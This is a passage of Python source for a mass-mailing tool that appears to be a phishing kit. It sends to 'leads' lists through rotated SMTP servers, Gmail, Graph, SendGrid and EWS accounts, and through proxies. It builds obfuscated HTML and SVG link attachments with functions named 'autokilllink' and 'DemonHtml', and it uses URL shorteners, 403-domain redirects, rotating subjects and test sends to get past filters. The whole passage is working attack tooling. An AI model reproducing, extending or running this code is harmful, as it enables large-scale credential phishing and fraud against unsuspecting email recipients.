        current_api = get_next_gmail_api()
        if not current_api:
            print("[!] No available Gmail APIs left (all exhausted).")
            return
        sender_email_to_use = current_api['senderEmail']
    elif use_graph_api:
        current_api = get_next_graph_api()
        if not current_api:
            print("[!] No available Graph APIs left (all exhausted).")
            return
        sender_email_to_use = current_api['senderEmail']
    elif use_sendgrid_api:
        current_api = get_next_sg_api()
        if not current_api:
            print("[!] No available SendGrid APIs left (all exhausted).")
            return
        sender_email_to_use = current_api['senderEmail']
    else:
        sender_email_to_use = sfromemail

    from_header = formataddr((str(Header(sname, 'utf-8')), sender_email_to_use))
    base_subject = random.choice(SUBJECT_POOL)
    newsub = findString(emails, base_subject)['text']
    msg = MIMEMultipart('related')
    msg['From'] = from_header
    msg['To'] = emails
    msg['Subject'] = Header(newsub, 'utf-8')
    msg['X-Priority'] = msg_priority
    msg.attach(corpo)

    if useattach:
        htmlfilen = config.get('DOC OPTION', 'attachment')
        html_ext = Path(htmlfilen).suffix.lower()
        final_name = findString(emails, sfile)['text']
        renamed_path = os.path.join("MAX_FILES", final_name)
        os.makedirs("MAX_FILES", exist_ok=True)
        if html_ext in ['.svg', '.html', '.htm']:
            htmlfile = add_attachment(emails, htmlfilen, final_name,
                                     autoKillHTML, attachtype)
        else:
            try:
                shutil.copyfile(htmlfilen, renamed_path)
                htmlfile = renamed_path
            except Exception as e:
                print(f"[!] Error copying non-HTML attachment: {e}")
                htmlfile = os.path.abspath(htmlfilen)
        attaches_to_delete_after_send.append(htmlfile)
        part = MIMEBase('application', "octet-stream")
        b = open(htmlfile, "rb").read()
        bs = encodebytes(b).decode()
        part.set_payload(bs)
        part.add_header('Content-Transfer-Encoding', 'base64')
        part.add_header('Content-Disposition', 'attachment',
                         filename=(Header(os.path.basename(htmlfile), 'utf-8').encode()))
        msg.attach(part)

    if useeml:
        try:
            eml_msg = MIMEMultipart('alternative')
            eml_msg['From'] = findString(emails, emlfrom)['text']
            eml_msg['To'] = findString(emails, emlto)['text']
            eml_msg['Subject'] = findString(emails, emlsub)['text']
            with open(emlletter, 'r', encoding='utf-8') as f:
                eml_html = f.read()
            eml_html = findString(emails, eml_html)['text']
            eml_msg.attach(MIMEText(eml_html, 'html'))
            real_emlattach = findString(emails, emlattach)['text'].strip()
            real_emlattachname = findString(emails, emlattachname)['text'].strip()
            if real_emlattach and os.path.exists(real_emlattach):
                with open(real_emlattach, 'rb') as f:
                    attach_part = MIMEBase('application', "octet-stream")
                    attach_part.set_payload(f.read())
                encoders.encode_base64(attach_part)
                attach_part.add_header('Content-Disposition', 'attachment',
                                     filename=real_emlattachname or os.path.basename(real_emlattach))
                eml_msg.attach(attach_part)
            eml_bytes = eml_msg.as_bytes()
            eml_part = MIMEBase('message', 'rfc822')
            eml_part.set_payload(eml_bytes)
            eml_part.add_header('Content-Disposition', 'attachment',
                                 filename=findString(emails, emlname)['text'])
            msg.attach(eml_part)
        except Exception as e:
            print(f"[!] Failed to generate EML attachment: {e}")

    if autokilllink:
        htmlfilen = auto_code(nlink)
        base_doc_name = os.path.splitext(findString(emails, sfile)['text'])[0]
        htmlfile = MakeHtmlLink(emails, f"{base_doc_name}.html", htmlfilen)
        attaches_to_delete_after_send.append(htmlfile)
        if autoKillHTML:
            htmlfile = DemonHtml(htmlfile)
        part = MIMEBase('application', "octet-stream")
        b = open(htmlfile, "rb").read()
        bs = encodebytes(b).decode()
        part.set_payload(bs)
        part.add_header('Content-Transfer-Encoding', 'base64')
        part.add_header('Content-Disposition', 'attachment',
                         filename=(Header(os.path.basename(htmlfile), 'utf-8').encode()))
        msg.attach(part)

    if autokilllink2:
        htmlfilen = auto_code_svg(nlink)
        base_doc_name = os.path.splitext(findString(emails, sfile)['text'])[0]
        htmlfile = MakeHtmlLink(emails, f"{base_doc_name}.svg", htmlfilen)
        attaches_to_delete_after_send.append(htmlfile)
        if autoKillHTML:
            htmlfile = DemonHtml(htmlfile)
        part = MIMEBase('application', "octet-stream")
        b = open(htmlfile, "rb").read()
        bs = encodebytes(b).decode()
        part.set_payload(bs)
        part.add_header('Content-Transfer-Encoding', 'base64')
        part.add_header('Content-Disposition', 'attachment',
                         filename=(Header(os.path.basename(htmlfile), 'utf-8').encode()))
        msg.attach(part)

    try:
        for up_imgsrc in src_imgs:
            if not os.path.exists('IMG'):
                os.makedirs('IMG')
            else:
                with open(up_imgsrc, 'rb') as imgo:
                    if up_imgsrc.endswith("svg"):
                        msgImage = MIMEImage(imgo.read(), _subtype="svg+xml")
                    elif up_imgsrc.endswith("webp"):
                        msgImage = MIMEImage(imgo.read(), _subtype="webp")
                    else:
                        msgImage = MIMEImage(imgo.read())
                msgImage.add_header('Content-ID',
                                   '<' + os.path.basename(up_imgsrc) + '>')
                msgImage.add_header('Content-Disposition', 'inline',
                                   filename=(Header(os.path.basename(up_imgsrc),
                                             'utf-8').encode()))
                msg.attach(msgImage)
    except Exception:
        pass

    if use_gmail_api:
        if send_via_gmail_api(emails, msg, from_header, current_api):
            proxy_info = f"Gmail API [{current_api['senderEmail']}]"
            timestamp = time.strftime("%H:%M:%S %p")
            print(
                f"{Fore.YELLOW}[ Success ]:{Style.RESET_ALL}  {timestamp}  "
                f"{Fore.CYAN}[ {emails} ]{Style.RESET_ALL}  "
                f"{Fore.GREEN}250 2.0.0 OK {Style.RESET_ALL} "
                f"sent from [{proxy_info}]"
            )
            if remove_sent:
                try:
                    with open(default_address, 'r', encoding='utf-8') as f:
                        lines = f.readlines()
                    with open(default_address, 'w', encoding='utf-8') as f:
                        for line in lines:
                            if line.strip().lower() != emails.strip().lower():
                                f.write(line)
                except Exception as e:
                    print(f"[!] Could not remove sent email: {emails} → {e}")
            return
        else:
            print("[!] Gmail API send failed – message NOT sent. Install Google pip")
            return

    elif use_graph_api:
        if send_via_graph_api(emails, msg, from_header, current_api):
            proxy_info = f"Graph API [{current_api['senderEmail']}]"
            timestamp = time.strftime("%H:%M:%S %p")
            print(
                f"{Fore.YELLOW}[ Success ]:{Style.RESET_ALL}  {timestamp}  "
                f"{Fore.CYAN}[ {emails} ]{Style.RESET_ALL}  "
                f"{Fore.GREEN}250 2.0.0 OK {Style.RESET_ALL} "
                f"sent from [{proxy_info}]"
            )
            if remove_sent:
                try:
                    with open(default_address, 'r', encoding='utf-8') as f:
                        lines = f.readlines()
                    with open(default_address, 'w', encoding='utf-8') as f:
                        for line in lines:
                            if line.strip().lower() != emails.strip().lower():
                                f.write(line)
                except Exception as e:
                    print(f"[!] Could not remove sent email: {emails} → {e}")
            return
        else:
            print("[!] Graph API send failed – message NOT sent. Install msal pip")
            return

    elif use_sendgrid_api:
        if send_via_sendgrid_api(emails, msg, from_header, current_api):
            proxy_info = f"SendGrid API  [{current_api['senderEmail']}]"
            timestamp = time.strftime("%H:%M:%S %p")
            print(
                f"{Fore.YELLOW}[ Success ]:{Style.RESET_ALL}  {timestamp}  "
                f"{Fore.CYAN}[ {emails} ]{Style.RESET_ALL}  "
                f"{Fore.GREEN}250 2.0.0 OK {Style.RESET_ALL} "
                f"sent from [{proxy_info}]"
            )
            if remove_sent:
                try:
                    with open(default_address, 'r', encoding='utf-8') as f:
                        lines = f.readlines()
                    with open(default_address, 'w', encoding='utf-8') as f:
                        for line in lines:
                            if line.strip().lower() != emails.strip().lower():
                                f.write(line)
                except Exception as e:
                    print(f"[!] Could not remove sent email: {emails} → {e}")
            return
        else:
            print("[!] SendGrid API send failed – message NOT sent. Install sendgrid pip")
            return

    sent_via_ews = False
    if use_ews:
        ews_inline = []
        for p in src_imgs:
            with open(p, 'rb') as f:
                ews_inline.append((os.path.basename(p), f.read()))
        import mimetypes
        ews_atts = []
        for a in attaches_to_delete_after_send:
            with open(a, 'rb') as f:
                payload = f.read()
            fn = os.path.basename(a)
            mimetype, _ = mimetypes.guess_type(a)
            mimetype = mimetype or 'application/octet-stream'
            ews_atts.append((fn, payload, mimetype))
        sent_via_ews = send_via_ews(
            host=ews_host,
            user=ews_user,
            pwd=ews_pass,
            to_addr=emails,
            from_addr=ews_user,
            from_name=sname,
            subject=newsub,
            html_body=nmsg,
            inline_imgs=ews_inline,
            attachments=ews_atts,
        )
        if sent_via_ews:
            proxy_info = "EWS (OWA)"
            timestamp = time.strftime("%H:%M:%S %p")
            print(
                f"{Fore.YELLOW}[ Success ]:{Style.RESET_ALL}  {timestamp}  "
                f"{Fore.CYAN}[ {emails} ]{Style.RESET_ALL}  "
                f"{Fore.GREEN}250 2.0.0 OK {Style.RESET_ALL} "
                f"sent from [{proxy_info}]"
            )
            if remove_sent:
                try:
                    with open(default_address, 'r', encoding='utf-8') as f:
                        lines = f.readlines()
                    with open(default_address, 'w', encoding='utf-8') as f:
                        for line in lines:
                            if line.strip().lower() != emails.strip().lower():
                                f.write(line)
                except Exception as e:
                    print(f"[!] Could not remove sent email: {emails} → {e}")
            time.sleep(int(secs))

    try:
        if not use_ews:
            try:
                if ConnectSMTP(
                        smtpserv,
                        int(port),
                        its_authy,
                        findString(emails, username)['text'],
                        password,
                        emails,
                        findString(emails, sender)['text'],
                        its_secure,
                        msg.as_string(),
                        mxhostname_mode,
                ):
                    if LAST_USED_PROXY:
                        proxy_info = f"{LAST_USED_PROXY['host']}:{LAST_USED_PROXY['port']}"
                    else:
                        proxy_info = "direct connection"
                    timestamp = time.strftime("%H:%M:%S %p")
                    print(f"{Fore.YELLOW}[ Success ]:{Style.RESET_ALL}  {timestamp}  "
                          f"{Fore.CYAN}[ {emails} ]{Style.RESET_ALL}  "
                          f"{Fore.GREEN}250 2.0.0 OK{Style.RESET_ALL} "
                          f"sent from [{proxy_info}]")
                    if remove_sent:
                        try:
                            with open(default_address, 'r', encoding='utf-8') as f:
                                lines = f.readlines()
                            with open(default_address, 'w', encoding='utf-8') as f:
                                for line in lines:
                                    if line.strip().lower() != emails.strip().lower():
                                        f.write(line)
                        except Exception as e:
                            print(f"[!] Could not remove sent email: {emails} → {e}")
                else:
                    print('[ Failed! ]: ' + Back.YELLOW + Fore.BLACK + ' '
                          + time.strftime("%H:%M:%S %p") + ' ' + Style.RESET_ALL
                          + Fore.RED + ' [ ' + emails + ' ]' + Style.RESET_ALL
                          + ' ' + Back.RED + ' 250 2.0.0 FAIL ' + Style.RESET_ALL)
            except Exception as e:
                with open('failed.log', 'a', encoding='utf-8') as fail_log:
                    fail_log.write(emails + '\n')
                while 'unexpectedly closed'.lower() in str(e).lower():
                    if ConnectSMTP(smtpserv, int(port), its_authy,
                                  findString(emails, username)['text'],
                                  password, emails,
                                  findString(emails, sender)['text'],
                                  its_secure, msg.as_string(),
                                  mxhostname_mode):
                        print('[ Success ]: ' + Back.YELLOW + Fore.BLACK + ' '
                              + time.strftime("%H:%M:%S %p") + ' ' + Style.RESET_ALL
                              + Fore.GREEN + ' [ ' + emails + ' ]' + Style.RESET_ALL
                              + ' ' + Back.GREEN + ' 250 2.0.0 OK ' + Style.RESET_ALL)
                    if remove_sent:
                        try:
                            with open(default_address, 'r', encoding='utf-8') as f:
                                lines = f.readlines()
                            with open(default_address, 'w', encoding='utf-8') as f:
                                for line in lines:
                                    if line.strip().lower() != emails.strip().lower():
                                        f.write(line)
                        except Exception as e:
                            print(f"[!] Could not remove sent email: {emails} → {e}")
                    with lock:
                        successfully_sent_emails.append(emails)
                    break
                else:
                    print('[ Failed! ]: ' + Back.YELLOW + Fore.BLACK + ' '
                          + time.strftime("%H:%M:%S %p") + ' ' + Style.RESET_ALL
                          + Fore.RED + ' [ ' + emails + ' ]' + Style.RESET_ALL
                          + ' ' + Back.RED + ' ' + str(e) + ' ' + Style.RESET_ALL)
    except Exception as e:
        with open('failed.log', 'a', encoding='utf-8') as fail_log:
            fail_log.write(emails + '\n')
        while 'unexpectedly closed'.lower() in str(e).lower():
            if ConnectSMTP(smtpserv, int(port), its_authy, username,
                           password, emails, sender, its_secure,
                           msg.as_string(), mxhostname_mode):
                print('[ Success ]: ' + Back.YELLOW + Fore.BLACK + ' '
                      + time.strftime("%H:%M:%S %p") + ' ' + Style.RESET_ALL
                      + Fore.GREEN + ' [ ' + emails + ' ]' + Style.RESET_ALL
                      + ' ' + Back.GREEN + ' 250 2.0.0 OK ' + Style.RESET_ALL)
                break
            else:
                print('[ Failed! ]: ' + Back.YELLOW + Fore.BLACK + ' '
                      + time.strftime("%H:%M:%S %p") + ' ' + Style.RESET_ALL
                      + Fore.RED + ' [ ' + emails + ' ]' + Style.RESET_ALL
                      + ' ' + Back.RED + ' ' + str(e) + ' ' + Style.RESET_ALL)
    finally:
        if attaches_to_delete_after_send:
            for filedelete in attaches_to_delete_after_send:
                if os.path.isfile(filedelete):
                    try:
                        os.remove(filedelete)
                    except OSError as e:
                        print(f"[Cleanup Error] Could not delete {filedelete}: {e}")
        
        # Add cleanup for temporary directories
        temp_dirs = ["MAX_FILES", "MAX_PICS", "ATT"]
        for temp_dir in temp_dirs:
            if os.path.exists(temp_dir):
                try:
                    # Remove all files in temp directories
                    for file in os.listdir(temp_dir):
                        file_path = os.path.join(temp_dir, file)
                        if os.path.isfile(file_path):
                            os.remove(file_path)
                    # Optionally remove the directories (comment out if you want to keep dirs)
                    # os.rmdir(temp_dir)
                except Exception as e:
                    print(f"[Cleanup Error] Could not clean {temp_dir}: {e}")

class dmailer(threading.Thread):
    def __init__(self, queue):
        threading.Thread.__init__(self)
        self.queue = queue

    def run(self):
        while True:
            try:
                (self.default_address, self.smtpserv, self.port, self.its_authy, 
                 self.username, self.password, self.fromemail, self.sender, 
                 self.its_secure, self.mxhostname_mode) = self.queue.get()

                Sendout(self.default_address, self.smtpserv, self.port, self.its_authy, 
                        self.username, self.password, self.fromemail, self.sender, 
                        self.its_secure, self.mxhostname_mode)
            except Exception:
                pass
            finally:
                self.queue.task_done()

def RandomSMTP(file):
    try:
        lines = open(file).read().splitlines()
        myline =random.choice(lines)
        return myline
    except Exception as ex:
        template = "[SMTP RANDOM ERROR]: exception type {0}. :\n{1!r}"
        message = template.format(type(ex).__name__, ex.args)
        print(message)
        #print("Next entry.")
        exit(0)

def RandomArraySMTP(file="config/smtp.txt"):
    mother_smtp_array = []
    lines = open(file).read().splitlines()
    for line_number,smtp_line in enumerate(lines):
        #print(line_number)
        table_row = {'smtp_id': 'smtp'+str(line_number), 'smtp_reset_time': '', 'smtp_count': str(0)}
        smtpSplit = smtp_line.split(' ; ')
        table_row['smtp_server'] = smtpSplit[0]
        table_row['smtp_port'] = smtpSplit[1] 
        table_row['smtp_authy'] = smtpSplit[6]
        table_row['smtp_username'] = smtpSplit[2]
        table_row['smtp_password'] = smtpSplit[3]
        table_row['msg_fromemail'] = smtpSplit[7]
        table_row['smtp_fromemail'] = smtpSplit[4]
        table_row['smtp_secure'] = smtpSplit[5]
        table_row['smtp_max'] = smtpSplit[8] if smtpSplit[8] else str(1000)
        mother_smtp_array.append(table_row)
        #print(table_row)
    #print(mother_smtp_array)
    return mother_smtp_array

SCREENSHOT_PARAMS = {}
QR_PARAMS = {}
toDelete = []

try:
    validate()
    colorama.init()
    if os.path.isfile('setup.ini'):
        config = configparser.ConfigParser(strict=False,interpolation=None)
        config.read("setup.ini", "utf8")
        smtpserv = config.get('SMTP', 'smtpserv')
        port = config.get('SMTP', 'port')
        username = config.get('SMTP', 'username')
        password = config.get('SMTP', 'password')
        secure = config.get('SMTP', 'secure')
        authy = config.get('SMTP', 'authy')
        sender = config.get('SMTP', 'fromemail')
        name = config.get('SEND INFO', 'fromname')
        priority = config.get('SMTP', 'priority')
        fromemail = config.get('SEND INFO', 'fromemail')
        link = config.get('SEND INFO', 'link')
        msg_priority = config.get('SEND INFO', 'priority')
        use_ews = config.getboolean('OWA', 'ews_enabled', fallback=False)
        ews_host = config.get('OWA', 'host', fallback='').strip()
        ews_user = config.get('OWA', 'username', fallback='').strip()
        ews_pass = config.get('OWA', 'password', fallback='').strip()
        use_gmail_api = False; gmail_rotate = False; gmail_sendcount = 0; gmail_apis = []; gmail_api_index = 0
        use_graph_api = False; graph_rotate = False; graph_sendcount = 0; graph_apis = []; graph_api_index = 0
        use_sendgrid_api = False; sg_rotate = False; sg_sendcount = 0; sg_apis = []; sg_api_index = 0
        
        try:
            with open("setup.ini", "r", encoding="utf8") as f:
                current_section = None
                current_item = {}
                for line in f:
                    line = line.strip()
                    if not line or line.startswith(";"): continue
                    if line.startswith("[") and line.endswith("]"):
                        if current_section == "GSUITE" and current_item.get('clientId'):
                            current_item['sent_count'] = 0; gmail_apis.append(current_item)
                        elif current_section == "MICROSOFT" and current_item.get('clientId'):
                            current_item['sent_count'] = 0; graph_apis.append(current_item)
                        elif current_section == "SENDGRID" and current_item.get('api_key'):
                            current_item['sent_count'] = 0; sg_apis.append(current_item)
                        current_section = line[1:-1].upper()
                        current_item = {}
                        continue
                    if ":" in line:
                        key, val = [x.strip() for x in line.split(":", 1)]
                        kl = key.lower()
                        if current_section == "GSUITE":
                            if kl == "gmail_api": use_gmail_api = (val.lower() == "true")
                            elif kl == "rotate": gmail_rotate = (val.lower() == "true")
                            elif kl in ["sendcountapi", "sendcount"]: gmail_sendcount = int(val)
                            elif kl == "clientid":
                                if current_item.get('clientId'):
                                    current_item['sent_count'] = 0; gmail_apis.append(current_item); current_item = {}
                                current_item['clientId'] = val
                            elif kl == "clientsecret": current_item['clientSecret'] = val
                            elif kl == "refreshtoken": current_item['refreshToken'] = val
                            elif kl == "senderemail": current_item['senderEmail'] = val
                        elif current_section == "MICROSOFT":
                            if kl == "graph_api": use_graph_api = (val.lower() == "true")
                            elif kl == "rotate": graph_rotate = (val.lower() == "true")
                            elif kl in ["sendcountapi", "sendcount"]: graph_sendcount = int(val)
                            elif kl == "clientid":
                                if current_item.get('clientId'):
                                    current_item['sent_count'] = 0; graph_apis.append(current_item); current_item = {}
                                current_item['clientId'] = val
                            elif kl == "tenantid": current_item['tenantId'] = val
                            elif kl == "cache_file": current_item['cache_file'] = val
                            elif kl == "senderemail": current_item['senderEmail'] = val
                        elif current_section == "SENDGRID":
                            if kl == "sendgrid_api": use_sendgrid_api = (val.lower() == "true")
                            elif kl == "rotate": sg_rotate = (val.lower() == "true")
                            elif kl == "sendcount": sg_sendcount = int(val)
                            elif kl == "api_key":
                                if current_item.get('api_key'):
                                    current_item['sent_count'] = 0; sg_apis.append(current_item); current_item = {}
                                current_item['api_key'] = val
                            elif kl == "senderemail": current_item['senderEmail'] = val
                if current_section == "GSUITE" and current_item.get('clientId'):
                    current_item['sent_count'] = 0; gmail_apis.append(current_item)
                elif current_section == "MICROSOFT" and current_item.get('clientId'):
                    current_item['sent_count'] = 0; graph_apis.append(current_item)
                elif current_section == "SENDGRID" and current_item.get('api_key'):
                    current_item['sent_count'] = 0; sg_apis.append(current_item)
        except Exception as e:
            print(f"[!] INI parse error: {e}")
            
        f_loadsmtp = config.get('OPTION', 'loadsmtp')
        loadlink = config.getboolean('OPTION', 'loadlink')
        f_inbuiltsmtp = config.getboolean('OPTION', 'inbuiltsmtp')
        if f_inbuiltsmtp:
            smtpserv = custom_smtp["smtpserv"]
            port = custom_smtp["port"]
            username = custom_smtp["username"]
            password = custom_smtp["password"]
            secure = custom_smtp["secure"]
            authy = custom_smtp["authy"]
            sender = config.get('SEND INFO', 'fromemail')
            msg_priority = config.get('SEND INFO', 'priority')
        default_address = config.get('OPTION', 'leads')
        subject = config.get('SEND INFO', 'subject')
        loadsub = config.getboolean('OPTION', 'Loadsub', fallback=False)
        SUBJECT_POOL: list[str] = []
        if loadsub:
            subject_path = os.path.join("CONFIG", "subject.txt")
            if os.path.isfile(subject_path):
                with open(subject_path, "r", encoding="utf-8") as f:
                    SUBJECT_POOL = [ln.strip() for ln in f if ln.strip()]
        if not SUBJECT_POOL:
            SUBJECT_POOL = [subject]
        msgtype = config.get('OPTION', 'mstype')
        secs = config.get('OPTION', 'delay')
        Usepool = config.getboolean('OPTION', 'Usepool')
        Poolsends = config.getint('OPTION', 'Poolsends')
        Poolcooldown = config.getint('OPTION', 'Poolcooldown')
        useRedirect = config.get('OPTION', 'useRedirect')
        domain403 = config.get('OPTION', '403domain')
        obfuscation_level = config.getint('OPTION', 'obfuscate')
        UseTinyUrl = config.get('SHORT OPTION', 'UseTinyUrl')
        UseIsGdUrl = config.get('SHORT OPTION', 'UseIsGdUrl')
        UseDaGdUrl = config.get('SHORT OPTION', 'UseDaGdUrl')
        UseCuttlyUrl = config.get('SHORT OPTION', 'UseCuttlyUrl')
        UseOsdblinkUrl = config.get('SHORT OPTION', 'UseOsdblinkUrl')
        UseClckruUrl = config.get('SHORT OPTION', 'UseClckruUrl')
        useeml = config.getboolean('EML OPTION', 'useeml')
        emlfrom = config.get('EML OPTION', 'emlfrom')
        emlto = config.get('EML OPTION', 'emlto')
        emlletter = config.get('EML OPTION', 'emlletter')
        emlsub = config.get('EML OPTION', 'emlsub')
        emlname = config.get('EML OPTION', 'emlname')
        emlattach = config.get('EML OPTION', 'emlattach')
        emlattachname = config.get('EML OPTION', 'emlattachname')
        useattach = config.get('DOC OPTION', 'useattach')
        sfile = config.get('DOC OPTION', 'attachname')
        doctit = config.get('DOC OPTION', 'doctit')
        attachtype = config.get('DOC OPTION', 'attachtype')
        Docsecs = config.get('DOC OPTION', 'CreationDelay')
        AutoHtml = config.get('DOC OPTION', 'UseautolinkHTML')
        AutoSvg = config.get('DOC OPTION', 'UseautolinkSVG')
        KillHTML = config.get('DOC OPTION', 'EncryptHTML')
        IgnoreEmail = config.get('OPTION', 'IgnoreEmail')
        IGNList = config.get('OPTION', 'IGNList')
        IGType = config.get('OPTION', 'IGType')
        send_test = config.getboolean('OPTION', 'Sendtest')
        send_test_count = config.getint('OPTION', 'Testcount')
        send_test_mail = config.get('OPTION', 'Testmail')
        remove_sent = config.getboolean('OPTION', 'Removesent')
        mxhostname_mode = config.getint('OPTION', 'mxhostname')
        threads = config.get('OPTION', 'thread')
        UsePause = config.get('OPTION', 'UsePause')
        UseProxy = config.get('OPTION', 'UseProxy')
        PauseForSecs = config.get('OPTION', 'PauseForSecs')
        AfterSendEmail = config.get('OPTION', 'AfterSendEmail')
        SCREENSHOT_PARAMS['imagetype'] = config.get('Images', 'screenshootimagetype')
        SCREENSHOT_PARAMS['sizes'] = config.get('Images', 'screenshotimagesizes')
        QR_PARAMS['imagetype'] = config.get('Images', 'qrimagetype')
        QR_PARAMS['color'] = config.get('Images', 'qrcolor')
        QR_PARAMS['bgcolor'] = config.get('Images', 'qrbgcolor')
        QR_PARAMS['box_size'] = config.get('Images', 'qrbox')
        QR_PARAMS['border'] = config.get('Images', 'qrborder')
        UseTinyUrl = True if UseTinyUrl == '1' else False
        UseIsGdUrl = True if UseIsGdUrl == '1' else False
        UseDaGdUrl = True if UseDaGdUrl == '1' else False
        UseCuttlyUrl = True if UseCuttlyUrl == '1' else False
        UseOsdblinkUrl = True if UseOsdblinkUrl == '1' else False
        UseClckruUrl = True if UseClckruUrl == '1' else False
        UsePause = True if UsePause == 'True' else False
        UseProxy = True if UseProxy == 'True' else False
        if UseProxy:
            _PROXY_LIST = load_proxies()
            _loaded_proxies, _live_proxies = _check_proxies(_PROXY_LIST)
        else:
            _PROXY_LIST = []
            _loaded_proxies = _live_proxies = 0
        loadsmtp = True if f_loadsmtp == 'True' else False
        inbuiltsmtp = True if f_inbuiltsmtp == 'True' else False
        its_authy = True if authy == 'True' else False
        useattach = True if useattach == 'True' else False
        its_secure = True if secure == 'True' else False
        use_sort = True if IgnoreEmail == 'True' else False
        autokilllink = True if AutoHtml == 'True' else False
        autokilllink2 = True if AutoSvg == 'True' else False
        autoKillHTML = True if KillHTML == 'True' else False
    
    useRandomSmtp = False
    istoken = True
    Count = 0
    if istoken:
        successfully_sent_emails = []
        lock = threading.Lock()
        try:
            texto = codecs.open(config.get('DOC OPTION', 'letter'), 'r', 'utf8').read()
            file = default_address
            inputs = open(file, 'r').read().splitlines()
        except Exception as e:
            print(str(e))
            exit()
        if use_sort:
            lines = open(file).read()
            inputs = list(sort_leads(lines, IGNList, IGType))
        if Usepool:
            print(f"{Back.YELLOW}{Fore.BLACK} [POOLING ENABLED] Threads DISABLED — Using batch mode...{Style.RESET_ALL}")
            smtp_pool = RandomArraySMTP()
            smtp_index = 0
            for i in range(0, len(inputs), Poolsends):
                batch = inputs[i:i+Poolsends]
                if smtp_index >= len(smtp_pool):
                    smtp_index = 0
                smtp = smtp_pool[smtp_index]
                smtp_index += 1
                for email in batch:
                    email = email.strip().lower()
                    if check(email):
                        Sendout(email,
                                smtp['smtp_server'], smtp['smtp_port'],
                                smtp['smtp_authy'], smtp['smtp_username'], smtp['smtp_password'],
                                smtp['msg_fromemail'], smtp['smtp_fromemail'],
                                smtp['smtp_secure'], mxhostname_mode)
                    else:
                        print('[ Invalid ]:', email)
                print(f"{Back.CYAN}{Fore.BLACK} [POOL] Sleeping {Poolcooldown}s... {Style.RESET_ALL}")
                time.sleep(Poolcooldown)
        else:
            print(f"{Back.GREEN}{Fore.BLACK} [THREAD MODE ENABLED] Using concurrency...{Style.RESET_ALL}")
            queue = queue.Queue()
            if loadsmtp:
                smtp_file = "config/smtp.txt"
                if os.path.exists(smtp_file) and os.path.getsize(smtp_file) > 0:
                    with open(smtp_file, "r", encoding="utf-8") as f:
                        smtp_lines = [line for line in f if line.strip()]
                    smtp_count = len(smtp_lines)
                    print(f"MULTI SMTP/ROTATION ENABLED ({smtp_count} loaded)")
                    useRandomSmtp = True
                else:
                    print("SMTP File either exists and is empty or does not exist")
                    exit()
            if loadlink:
                link_file = "config/link.txt"
                if os.path.exists(link_file) and os.path.getsize(link_file) > 0:
                    with open(link_file, "r", encoding="utf-8") as f:
                        link_lines = [line for line in f if line.strip()]
                    link_count = len(link_lines)
                    print(f"MULTI LINK/URL ROTATION ENABLED ({link_count} loaded)")
                else:
                    print("LINK File either exists and is empty or does not exist")
                    exit()
            for i in range(int(threads)):
                t = dmailer(queue)
                t.daemon = True
                t.start()
            email_sent_counter = 0
            for i in inputs:
                email = i.strip().lower()
                if check(email):
                    email_sent_counter += 1
                    if useRandomSmtp:
                        smtp_list = RandomArraySMTP()
                        selected_smtp = random.sample(smtp_list, 1)[0]
                        while int(selected_smtp['smtp_count']) >= int(selected_smtp['smtp_max']):
                            selected_smtp = random.sample(smtp_list, 1)[0]
                            print("{0} MaxLimit reached → rotating...".format(selected_smtp['smtp_id']))
                        selected_smtp['smtp_count'] = str(int(selected_smtp['smtp_count']) + 1)
                        if int(selected_smtp['smtp_count']) >= int(selected_smtp['smtp_max']):
                            with open("config/smtp.txt", "r", encoding="utf-8") as f:
                                lines = f.readlines()
                            with open("config/smtp.txt", "w", encoding="utf-8") as f:
                                for l in lines:
                                    parts = [p.strip() for p in l.split(";")]
                                    if len(parts) < 9:
                                        f.write(l)
                                        continue
                                    if (parts[2] == selected_smtp['smtp_username'] and
                                        parts[3] == selected_smtp['smtp_password']):
                                        parts[8] = "0"
                                        f.write(" ; ".join(parts) + "\n")
                                    else:
                                        f.write(l)
                        smtpserv = selected_smtp['smtp_server']
                        port = selected_smtp['smtp_port']
                        its_authy = selected_smtp['smtp_authy']
                        username = selected_smtp['smtp_username']
                        password = selected_smtp['smtp_password']
                        fromemail = selected_smtp['msg_fromemail']
                        sender = selected_smtp['smtp_fromemail']
                        its_secure = selected_smtp['smtp_secure']
                    queue.put((email,
                               smtpserv,
                               port,
                               its_authy,
                               username,
                               password,
                               fromemail,
                               sender,
                               its_secure,
                               mxhostname_mode))
                    if send_test and email_sent_counter >= send_test_count:
                        print(f"{Back.CYAN}{Fore.BLACK} [!] Reached {send_test_count}. Sending test to {send_test_mail}... {Style.RESET_ALL}")
                        queue.put((send_test_mail,
                                   smtpserv,
                                   port,
                                   its_authy,
                                   username,
                                   password,
                                   fromemail,
                                   sender,
                                   its_secure,
                                   mxhostname_mode))
                        email_sent_counter = 0
                else:
                    print('[ Invalid ]:', email)
            queue.join()
    else:
        exit()
except Exception as e:
    print(f"[!] Exception: {str(e)} exiting...")
    exit()
